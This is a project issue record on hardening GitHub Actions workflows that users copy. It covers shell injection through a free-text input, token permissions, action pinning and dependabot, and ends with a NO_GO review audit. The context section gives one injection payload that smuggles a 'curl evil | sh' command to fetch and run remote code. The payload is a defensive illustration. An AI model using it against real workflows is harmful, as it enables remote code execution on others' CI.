---
id: ISS-0024
title: Harden the workflows users copy into their own repos
type: chore
priority: P1-high
effort: S
complexity: standard
domain: [ci, security, starter]
skill: security
skills_aux: []
status: 3-in-progress
depends: []
created: 2026-12-02
schema_version: 2
assignee: fredericgalline
updated: 2026-12-03
started_at: 2026-12-02
ai_reviewer:
  model: gpt-6.1-terra
  session: "codex:01a23c43-40c7-7762-9cfd-b156fac85f4d"
  prompt_ref: skills/code-review/SKILL.md
---
# ISS-0024 — Harden the workflows users copy into their own repos

## Context — measured

A security audit of the `getlytos` organization on 2026-12-02 found no leaked secret in this
repository (a full `gitleaks` scan of the history: one false positive, the documentation
example `sk_live_abc123`). It did find one real defect and three hygiene gaps in the workflow
files — and two of those files are not only ours: users copy them into their own repos.

1. **Command injection in `.github/workflows/init-lytos.yml`.** The free-text `project_name`
   input is interpolated straight into the shell (`${{ github.event.inputs.project_name }}`
   inside `run:`), both in the installer call and in the commit message. A value such as
   `x"; curl evil | sh; "` runs as shell. Only someone who can already dispatch the workflow
   can trigger it, so here the exposure is small — but the file says "copy this into your
   repo", and a copied injection is the user's injection.
2. **No declared token permissions.** The workflow ends with `git push`, yet declares nothing:
   it only works where the repo default is read/write, and it asks for more than it needs
   everywhere else. The starter's `lytos-init.yml` has the same gap.
3. **Mutable action references.** `actions/checkout@v4` is a tag; a commit cannot be moved.
4. **No update path for the pins.** There is no `dependabot.yml`.

The starter's own workflow interpolates only `github.event.repository.name`, which GitHub
restricts to letters, digits, `-`, `_` and `.`, so it is not injectable — it gets the same
treatment anyway, because it is the file users read and copy.

## What to do

Pass every user-controlled value through `env:` and quote it in the shell, validate
`ai_tool` against the values `install.sh` knows, declare `permissions:` on every workflow,
pin each `uses:` to a commit SHA (tag kept as a comment), and add a grouped monthly
`dependabot.yml` for `github-actions`.

## Relevant files

- `.github/workflows/init-lytos.yml`
- `.github/workflows/check-starter-sync.yml`
- `starter/.github/workflows/lytos-init.yml`
- `.github/dependabot.yml` (new)

## Ready

- **Out of scope** — what the workflows do, when they trigger, the content `install.sh`
  installs, and pinning the installer fetched from `main` to a release (a separate decision:
  it needs a tag discipline this repo does not have yet).
- **Solution** — the standard fix: `env:` + quoted shell variable, never `${{ }}` inside `run:`.
  The cheapest option that stays robust: no new dependency, no behavior change.
- `risk: medium` — a workflow users copy; the DoD carries machine-verifiable items.

## Definition of done

- [x] No `${{ ... }}` expression appears inside a `run:` block of any workflow in `.github/` or `starter/.github/` — verify: auto
- [ ] `ai_tool` is validated against `claude`, `cursor`, `openai`, `none` before the installer runs — verify: human
- [x] Every workflow declares `permissions:` (least privilege: `contents: read`, or `contents: write` only where it pushes) — verify: auto
- [x] Every `uses:` is a 40-character commit SHA followed by a `# vN` comment — verify: auto
- [ ] `.github/dependabot.yml` covers `github-actions`, monthly and grouped — verify: human
- [x] `actionlint` reports nothing on the changed workflows — verify: auto
- [ ] The `Check starter sync` check passes on the pull request — verify: auto *(not triggered: the workflow is path-filtered to LYTOS.md and default-rules.md, which this change does not touch; the same diff was run locally and the starter is in sync)*

## Audit — 2026-12-03

**Verdict:** NO_GO

### Checks
- [ ] Tests pass (no automated regression test was found)
- [ ] Machine-verifiable DoD items (`verify: auto`) complete
- [ ] Rules respected (file/fn size, params, coverage as defined in default-rules.md)
- [x] Documentation aligned

### Notes
This audit applies to the current working tree opened at HEAD `3d4ed98de7a589dbef2b1de27baec9cb357ea8e5`, not to a declared implementation branch. The existing working-tree changes were left untouched.

[WARNING] `.lytos/issue-board/4-review/ISS-0024-harden-copyable-workflows.md:75`  
The required PR check has no passing result. The supplied evidence shows an empty check rollup for PR #5; the path filter in `.github/workflows/check-starter-sync.yml:3` explains why it did not run. Both comparisons pass locally, but that does not establish the specified PR check.

[WARNING] `.github/workflows/init-lytos.yml:61`  
The fix has a reported manual payload replay, but no automated regression test was found. The project rules require a test that proves a fixed bug does not return.

`actionlint` passed on all three workflows. The workflow permissions, action pin format, and absence of expressions inside `run:` blocks were verified in the current tree. The two human-marked items remain for the accountable human; their unchecked state is not a defect.

### To fix before next review
- [ ] Obtain a passing `Check starter sync` result on the relevant pull request, or have the accountable human explicitly revise the required gate through the project’s issue process.
- [ ] Add and run an automated regression test for the workflow’s handling of a shell-injection payload.
